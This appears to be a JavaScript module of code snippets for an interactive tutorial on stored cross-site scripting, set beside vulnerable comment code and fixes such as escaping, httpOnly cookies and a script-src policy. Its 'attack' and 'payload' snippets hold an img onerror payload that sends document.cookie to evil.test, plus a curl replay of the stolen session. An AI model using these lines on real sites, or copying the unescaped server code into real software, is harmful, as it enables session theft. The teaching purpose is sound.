// Code shown beside each demo. A trailing //#tag marks the lines a step lights up.

export const render = `const comment = form.comment.value;

// innerHTML: the browser parses it as HTML
li.innerHTML = comment;                      //#html

// textContent: it stays one piece of text
li.textContent = comment;                    //#text

list.append(li);`;

export const server = `app.post("/comments", async (req, res) => {   //#save
  await db.comments.insert({ body: req.body.text }); //#save
  res.redirect("/post/7");
});

app.get("/post/7", async (req, res) => {        //#load
  const comments = await db.comments.all();      //#load
  const items = comments.map((c) => \`<li>\${c.body}</li>\`); //#render
  res.send(\`<ul>\${items.join("")}</ul>\`);       //#render
});`;

export const attack = `// what runs in the victim's browser
const sid = document.cookie;                   //#runs
fetch("https://evil.test/c?" + sid);           //#send

// later, on the attacker's laptop
curl -H "Cookie: \${sid}" https://blog.test/me  //#use`;

export const unsafe = `// the value goes in exactly as typed
html = \`<p>\${text}</p>\`;                     //#text
html = \`<input value="\${text}">\`;            //#attr
html = \`<a href="\${text}">my site</a>\`;      //#link`;

export const safe = `const escapeHtml = (s) => s
  .replaceAll("&", "&amp;").replaceAll("<", "&lt;") //#esc
  .replaceAll(">", "&gt;").replaceAll("\\"", "&quot;") //#esc
  .replaceAll("'", "&#39;");                     //#esc

html = \`<p>\${escapeHtml(text)}</p>\`;          //#text
html = \`<input value="\${escapeHtml(text)}">\`; //#attr

// escaping alone keeps javascript: links alive
const ok = text.startsWith("https://") || text.startsWith("http://"); //#link
const url = ok ? text : "#";                   //#link
html = \`<a href="\${escapeHtml(url)}">my site</a>\`;  //#link`;

export const headers = `res.cookie("sid", session.id, {            //#cookie
  secure: true,                               //#cookie
  httpOnly: true, // hidden from document.cookie //#httponly
});

res.set("Content-Security-Policy",            //#csp
  "script-src 'self'");  // no inline scripts  //#csp`;

export const payload = `<!-- the stored comment -->
<img src="x" onerror="                         //#run
  const sid = document.cookie;                 //#read
  fetch(\`https://evil.test/c?\${sid}\`);         //#send
">`;
